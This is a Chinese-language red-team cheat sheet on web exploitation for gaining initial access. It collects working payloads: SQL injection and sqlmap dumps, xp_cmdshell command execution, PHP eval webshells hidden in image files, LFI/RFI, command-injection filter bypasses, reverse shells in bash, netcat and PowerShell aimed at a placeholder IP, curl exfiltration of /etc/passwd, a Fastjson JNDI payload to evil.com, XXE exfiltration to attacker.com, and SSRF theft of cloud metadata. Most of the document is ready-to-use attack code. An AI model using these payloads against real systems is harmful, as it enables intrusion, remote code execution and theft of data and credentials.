# 03 - Web漏洞利用

> 外网打点的核心手段。掌握各类Web漏洞的利用方法与绕过技巧，是红队攻防的基本功。

---

## 一、SQL注入

### 1.1 手工注入基础

```sql
-- MySQL 联合查询注入
ORDER BY 3--+          -- 判断字段数
UNION SELECT 1,2,3--+   -- 判断显示位
UNION SELECT 1,user(),database()--+
UNION SELECT 1,table_name,4 FROM information_schema.tables WHERE table_schema=database()--+
UNION SELECT 1,column_name,4 FROM information_schema.columns WHERE table_name='users'--+
UNION SELECT 1,concat(username,0x3a,password),3 FROM users--+

-- MySQL 报错注入
AND updatexml(1,concat(0x7e,user(),0x7e),1)--+
AND extractvalue(1,concat(0x7e,user(),0x7e))--+
AND exp(~(SELECT * FROM (SELECT user())a))--+

-- MySQL 盲注
AND ascii(substr(user(),1,1))>100--+          -- 布尔盲注
AND if(ascii(substr(user(),1,1))>100,sleep(3),0)--+  -- 时间盲注
AND (select 1 from (select sleep(3))a)--+        -- 延迟注入

-- MSSQL 注入
ORDER BY 3;--
UNION SELECT 1,2,3;--
UNION SELECT 1,user,4 FROM master..sysdatabases;--
UNION SELECT 1,name,4 FROM sysobjects WHERE xtype='U';--
xp_cmdshell 'whoami'  -- 命令执行

-- Oracle 注入
UNION SELECT 1,user,3 FROM dual--
UNION SELECT 1,table_name,3 FROM all_tables WHERE owner='SYS'--
AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)--  -- 时间盲注

-- PostgreSQL 注入
UNION SELECT 1,2,4;--
UNION SELECT 1,current_user,4;--
COPY (SELECT 1) TO '/tmp/test.txt';  -- 写文件
```

### 1.2 Sqlmap 高级用法

```bash
# 基础注入
sqlmap -u "http://target.com/page?id=1" --batch --dbs
sqlmap -u "http://target.com/page?id=1" --batch -D dbname --tables
sqlmap -u "http://target.com/page?id=1" --batch -D dbname -T users --dump

# POST注入
sqlmap -u "http://target.com/login" --data "user=admin&pass=123" --batch --dbs
sqlmap -r request.txt --batch --dbs

# Cookie注入
sqlmap -u "http://target.com/" --cookie "id=1" --batch --dbs

# 绕过WAF
sqlmap -u "http://target.com/page?id=1" --tamper=space2comment,charencode,charunicodeencode --batch
sqlmap -u "http://target.com/page?id=1" --randomize=1 --delay=1 --batch
sqlmap -u "http://target.com/page?id=1" --proxy="http://127.0.0.1:8080" --batch

# 读文件/写Webshell（需要特定权限）
sqlmap -u "http://target.com/page?id=1" --file-read="/etc/passwd"
sqlmap -u "http://target.com/page?id=1" --file-write="shell.php" --file-dest="/var/www/html/shell.php"

# SqlmapXPlus（国内增强版）
sqlmap -u "http://target.com/page?id=1" --tamper=wafstore,xforwardedfor,equnihex --batch
```

### 1.3 MSSQL 注入进阶

```sql
-- 开启xp_cmdshell
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;

-- 执行系统命令
EXEC xp_cmdshell 'whoami';
EXEC xp_cmdshell 'powershell -enc <BASE64>';

-- 写文件（利用xp_cmdshell + echo）
EXEC xp_cmdshell 'echo ^<?php @eval($_POST["cmd"]);?^> > C:\inetpub\wwwroot\shell.php';

-- 差异备份注入（站库分离绕过）
BACKUP DATABASE master TO DISK='C:\inetpub\wwwroot\shell.aspx' WITH DIFFERENTIAL;

-- 无回显利用（DNSLog带外）
EXEC master..xp_dirtree '\\your-dnslog.dnslog.cn\share';

-- 利用CLR集成执行命令（更隐蔽）
-- 需上传恶意DLL到数据库服务器
```

### 1.4 达梦数据库（DM）手工注入

```sql
-- 达梦数据库注入特点：
-- 与Oracle类似，使用 || 连接字符串
-- 系统表：SYSOBJECTS, SYSCOLUMNS

-- 判断注入
AND 1=1;--
AND 1=2;--

-- 联合查询
UNION SELECT 1,2,3 FROM DUAL;--
UNION SELECT 1,USER,3 FROM DUAL;--

-- 报错注入
AND 1=cast(user as int);--
AND 1=cast((SELECT table_name FROM all_tables WHERE rownum=1) as int);--

-- 布尔盲注
AND (SELECT COUNT(*) FROM SYSOBJECTS WHERE TYPE='S')>0;--
```

---

## 二、文件上传漏洞

### 2.1 绕过技巧大全

```
黑名单绕过：
├── 大小写绕过：.Php .pHp .PhP
├── 空格绕过：shell.php 
├── 点号绕过：shell.php.
├── ::$DATA绕过：shell.php::$DATA
├── 双写绕过：shell.pphphp
├── 解析漏洞组合：
│   ├── Apache：shell.php.xxx → 以.php解析
│   ├── IIS 6.0：shell.asp;.jpg
│   ├── Nginx：shell.jpg.php → 解析为php
│   └── Nginx空字节：shell.jpg%00.php
└── 黑名单扩展名：
    ├── PHP: .php5 .phtml .phps .phar
    ├── ASP: .asa .cer .cdx
    └── ASP.NET: .ashx .asmx .aspxx

白名单绕过：
├── 00截断（PHP < 5.3.4, magic_quotes_gpc=Off）
│   └── POST: filename="shell.php\0.jpg"
├── 解析漏洞：
│   ├── Apache多后缀：shell.php.xxx.yyy
│   └── IIS 6.0目录解析：/xxx.asp/shell.jpg
└── 文件头检测绕过：
    └── 图片马：GIF89a + webshell内容

内容检测绕过：
├── 图片马制作：copy /b normal.jpg + shell.php shell.jpg
├── GIF89a头 + PHP代码
├── 绕过getimagesize()：完整图片 + 追加PHP代码
└── 文件幻数绕过：
    ├── JPG: FF D8 FF E0
    ├── PNG: 89 50 4E 47
    └── GIF: 47 49 46 38
```

### 2.2 实战上传技巧

```bash
# 制作图片马
echo 'GIF89a' > shell.jpg
echo '<?php @eval($_POST["cmd"]); ?>' >> shell.jpg

# 使用exiftool写入PHP代码到图片元数据
exiftool -Comment='<?php @eval($_POST["cmd"]);?>' shell.jpg

# 条件竞争上传（并发上传+访问）
# 上传一个生成webshell的PHP文件：
# <?php file_put_contents('shell.php', '<?php @eval($_POST["cmd"]);?>'); ?>
# 在文件被删除前触发执行

# 配合文件包含：
# 上传图片马 → 文件包含触发：include.php?file=shell.jpg
```

### 2.3 解析漏洞详解

```
IIS 6.0 解析漏洞：
├── 目录解析：/test.asp/1.jpg → 1.jpg 当作ASP执行
├── 文件解析：test.asp;1.jpg → 当作ASP执行
└── 默认解析：.asa .cer .cdx 均当作ASP执行

IIS 7.0/7.5 解析漏洞：
└── test.jpg/.php → test.jpg 当作PHP执行（需开启FastCGI）

Apache 解析漏洞：
├── Apache 1.x/2.x：从右向左解析，遇不认识扩展名则继续向左
│   └── shell.php.xxx.yyy.zzz → 以.php解析
└── Apache SSI远程命令执行：上传.shtml文件

Nginx 解析漏洞：
├── Nginx 0.5.x/0.6.x/0.7 ≤ 0.7.65/0.8 ≤ 0.8.37：
│   └── test.jpg%00.php → 解析为php（空字节注入）
├── Nginx 0.8.41-1.5.6：
│   └── test.jpg/.php → 解析为php
└── 修复：cgi.fix_pathinfo=0
```

---

## 三、文件包含漏洞

### 3.1 LFI / RFI 利用

```php
// 常见包含函数
include(); include_once();
require(); require_once();
fopen(); readfile();

// 本地文件包含（LFI）
?file=../../../etc/passwd
?file=....//....//etc/passwd   // 过滤绕过
?file=....\\....\\windows\\win.ini

// 日志包含（Nginx/Apache访问日志）
?file=/var/log/nginx/access.log
# 先发送请求，User-Agent写入PHP代码，再包含日志文件

// Session文件包含
?file=/var/lib/php/sessions/sess_<SESSION_ID>
# 先往Session写入PHP代码，再包含session文件

// PHP伪协议
?file=php://filter/convert.base64-encode/resource=config.php  # 读取源码
?file=php://input              # 包含POST内容（需allow_url_include=On）
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=

// 远程文件包含（RFI，需allow_url_include=On）
?file=http://attacker.com/shell.txt
?file=ftp://attacker.com/shell.txt
```

### 3.2 进阶利用

```bash
# 利用php://expect（需expect扩展）
?file=expect://id

# 利用phar://反序列化（Phar协议）
# 制作phar文件 → 触发反序列化

# 包含ENVs（/proc/self/environ）
# 先往User-Agent写入PHP代码，再包含 /proc/self/environ

# 包含SSH authorized_keys
?file=../../../root/.ssh/authorized_keys

# 包含临时文件（已知临时文件名）
?file=/tmp/phpXXXXXX

# 绕过过滤
?file=..././..././etc/passwd    # 双写绕过
?file=..\..\..\windows\win.ini   # 反斜杠
```

---

## 四、命令注入

### 4.1 绕过技巧

```bash
# 空格绕过
cat</etc/passwd           # 使用<代替空格
cat${IFS}/etc/passwd     # 使用${IFS}
cat$IFS$/etc/passwd
{cat,/etc/passwd}        # 花括号执行

# 关键字过滤绕过
c''at /etc/passwd        # 单引号绕过
c\at /etc/passwd         # 反斜杠绕过
c${23}at /etc/passwd    # 变量替换（$23=at）
base64 -d <<< `echo Y2F0Cg==` | bash   # 编码绕过

# 命令分隔符
;          # 顺序执行
|          # 管道
||         # 前命令失败才执行后命令
&          # 后台执行
&&         # 前命令成功才执行后命令
`cmd`      # 命令替换
$(cmd)     # 命令替换

# 无回显判断
curl http://dnslog.cn/$(id | base64)     # DNS带外
ping -c 1 $(id | md5sum | cut -c1-8).dnslog.cn
sleep 5                                  # 时间盲注
```

### 4.2 实战利用

```bash
# 反弹Shell
bash -i >& /dev/tcp/1.2.3.4/4444 0>&1
bash -c 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1'
nc -e /bin/bash 1.2.3.4 4444
nc -e cmd.exe 1.2.3.4 4444      # Windows
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('1.2.3.4',4444);$s = $client.GetStream();[byte[]]$b = 0..65535|%{0};while(($i = $s.Read($b, 0, $b.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0, $i);$sb = (iex $data 2>&1 | Out-String );$sb = $sb + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sb);$s.Write($sendbyte,0,$sendbyte.Length);$s.Flush()};$client.Close()"

# DNSLog无回显验证
nslookup `whoami`.dnslog.cn
ping `whoami`.dnslog.cn -n 1
curl "http://dnslog.cn/[$(id)]"

# 利用ceurl带外
curl "http://1.2.3.4/$(cat /etc/passwd | base64 -w0)"
```

---

## 五、反序列化漏洞

### 5.1 Java反序列化

```
常见组件漏洞：
├── Apache Shiro（RememberMe反序列化）
│   ├── 默认密钥：kPH+bIxk5D2deZiIxcaowa==
│   ├── 检测：Cookie中RememberMe字段
│   └── 利用：ShiroAttack2 / shiro_rce.py
├── Fastjson（JSON反序列化）
│   ├── 检测：@type字段 / 报错信息
│   ├── 版本：1.2.24-1.2.83均有漏洞
│   └── 利用：fastjson_rce / marshalsec
├── Apache Commons Collections
│   └── Transformer链 / InvokerTransformer链
├── WebLogic（T3协议反序列化）
│   ├── CVE-2017-10271 / CVE-2018-2628
│   └── CVE-2020-14882 / CVE-2021-2394
└── Spring Framework
    ├── Spring Framework RCE（CVE-2022-22965）
    └── Spring Cloud Function SPEL
```

```bash
# Shiro 检测与利用
# 检测默认密钥
python3 shiro_rce.py check -u http://target.com/

# 利用（DNSLog验证）
python3 shiro_rce.py exploit -u http://target.com/ -c "dnslog-payload"

# Fastjson 检测
# 报错检测
{"@type":"java.net.Inet4Address","val":"dnslog.cn"}
# 利用
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://evil.com/Exploit","autoCommit":true}

# WebLogic T3 检测
nmap -n -v -p 7001,7002 --script weblogic-t3-info target.com
```

### 5.2 .NET反序列化

```bash
# ViewState反序列化
# 检测：页面包含 __VIEWSTATE 参数
# 利用工具：ViewStateDecoder / Blacklist3

# Resource File反序列化
# 上传.resx/.resources文件触发

# ActivitySurrogateSelector反序列化
# 利用YSoSerial.NET生成payload

# 工具
ysoserial.exe -f Netflix_AppSettings_ResourceDictionary -o base64 -c "cmd /c calc"
```

### 5.3 PHP反序列化

```php
// 常见Magic方法
__wakeup()    // unserialize()时调用
__destruct()   // 对象销毁时调用
__toString()   // 对象被当作字符串时调用
__call()       // 调用不存在的方法时调用

// 利用Phar协议触发反序列化
// 1. 制作phar文件（包含恶意序列化数据）
// 2. 触发：file_exists("phar://malicious.phar");

// 常见POP链
// Monolog RCE链
// SwiftMailer RCE链
// Laravel RCE链（PHAR + Symfony）
```

---

## 六、SSRF漏洞

### 6.1 利用场景

```bash
# 内网探测
curl -X POST "http://target.com/ssrf?url=http://127.0.0.1:80"
curl "http://target.com/ssrf?url=http://192.168.1.1:8080/admin"

# 云元数据窃取（AWS/Aliyun/TencentCloud）
http://target.com/ssrf?url=http://169.254.169.254/latest/meta-data/
http://target.com/ssrf?url=http://100.100.100.200/latest/meta-data/

# 利用Gopher协议
# Gopher可以发送任意TCP数据包
gopher://127.0.0.1:25/_HELO%20attacker%0D%0A...   # 发送邮件
gopher://127.0.0.1:6379/_*1%0D%0A$8%0D%0AFLUSHALL...  # 攻击Redis

# 利用Redis写Webshell（通过SSRF）
# 1. 利用SSRF访问Redis（未授权）
# 2. 发送Redis命令写入cron或webshell
```

### 6.2 绕过技巧

```
URL绕过：
├── 30x跳转绕过（自己搭建跳转服务）
├── 短域名绕过：tinyurl / bit.ly
├── 进制转换：
│   ├── 127.0.0.1 → 2130706433（十进制）
│   ├── 127.0.0.1 → 0x7F000001（十六进制）
│   └── 127.0.0.1 → 0177.0.0.1（八进制）
├── @符号绕过：http://allow.com@127.0.0.1/
├── 句号绕过：127。0。0。1
├── 利用DNS解析：xip.io / xip.name
└── 利用IPv6：http://[::1]/
```

---

## 七、XXE漏洞

### 7.1 利用方法

```xml
<!-- 读取本地文件 -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<foo>&xxe;</foo>

<!-- 盲注XXE（无回显） -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/xxe.dtd">%xxe;]>
<foo>test</foo>

<!-- xxe.dtd 内容 -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://attacker.com/?data=%file;'>">%eval;%exfiltrate;

<!-- 探测端口（Blind XXE） -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://127.0.0.1:8080">]>

<!-- 利用XXE进行SSRF -->
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/">]>
```

---

## 八、逻辑漏洞

### 8.1 越权漏洞

```
水平越权：同级别用户间越权访问
├── 修改URL中的用户ID：/userinfo?uid=1001 → /userinfo?uid=1002
├── 修改订单ID：/order/detail?order_id=20240101 → 遍历
└── 修改手机号/邮箱参数

垂直越权：低权限用户访问高权限功能
├── 直接访问管理员URL：/admin/users
├── 修改用户角色参数：role=user → role=admin
└── 替换Cookie/Session中的权限标识

修复检测：
├── 服务端是否校验权限
├── 是否依赖前端隐藏菜单做权限控制
└── Cookie中权限字段是否可预测/可篡改
```

### 8.2 支付/业务逻辑

```
常见逻辑漏洞：
├── 金额篡改：负数/0/小数溢出
├── 数量篡改：负数使总金额减少
├── 优惠券叠加：同一优惠券多次使用
├── 并发竞争：同时发起多个请求（ race condition）
├── 签名/校验绕过：删除签名参数/空签名
├── 验证码绕过：
│   ├── 验证码不过期（重复使用）
│   ├── 验证码在响应中返回
│   └── 验证码可爆破（4位纯数字）
└── 密码重置劫持：
    ├── 验证码暴力破解
    ├── 修改重置链接中的用户名参数
    └── 重置链接不过期
```

---

## 九、Web漏洞利用速查表

| 漏洞类型 | 检测工具 | 利用工具 | 优先级 |
|----------|
| SQL注入 | Sqlmap、SQLMapXPlus、Havij | Sqlmap、手工 | ⭐⭐⭐⭐⭐ |
| 文件上传 | 手工Fuzz、后缀字典 | 手工、Cknife/Godzilla | ⭐⭐⭐⭐⭐ |
| 反序列化 | ysoserial、fastjson检测脚本 | ysoserial、ShiroAttack2 | ⭐⭐⭐⭐ |
| SSRF | SSRF-Testing、手工 | Gopherus、手工 | ⭐⭐⭐⭐ |
| 命令注入 | 手工、代码审计 | 手工、反弹Shell | ⭐⭐⭐⭐ |
| 文件包含 | 手工、LFI Suite | 手工 | ⭐⭐⭐ |
| XXE | XXEinjector、手工 | 手工 | ⭐⭐⭐ |
| 逻辑漏洞 | 手工测试 | 手工、Burp Intruder | ⭐⭐⭐⭐ |
| XSS | XSStrike、手工 | BeEF、手工 | ⭐⭐（打点阶段次要） |

---

## 十、Web打点实战流程

```
1. 信息收集阶段
   ├── 识别Web框架/CMS/中间件
   ├── 扫描目录/备份文件/敏感接口
   ├── 提取JS中的API端点
   └── 识别WAF/CDN

2. 漏洞发现阶段
   ├── 被动漏洞扫描（nuclei/xray）
   ├── 手工测试高危入口（登录/上传/搜索）
   ├── 测试默认口令/弱口令
   └── 代码审计（若有源码）

3. 漏洞利用阶段
   ├── 优先尝试RCE类漏洞（反序列化/命令注入/文件上传）
   ├── 其次尝试SQL注入（获取账号密码）
   ├── 结合SSRF扩大攻击面
   └── 获取WebShell/初始立足点

4. 权限提升阶段
   ├── 判断Web服务运行权限
   ├── 尝试提权（见04_主机渗透）
   └── 窃取凭据（见04_主机渗透）
```
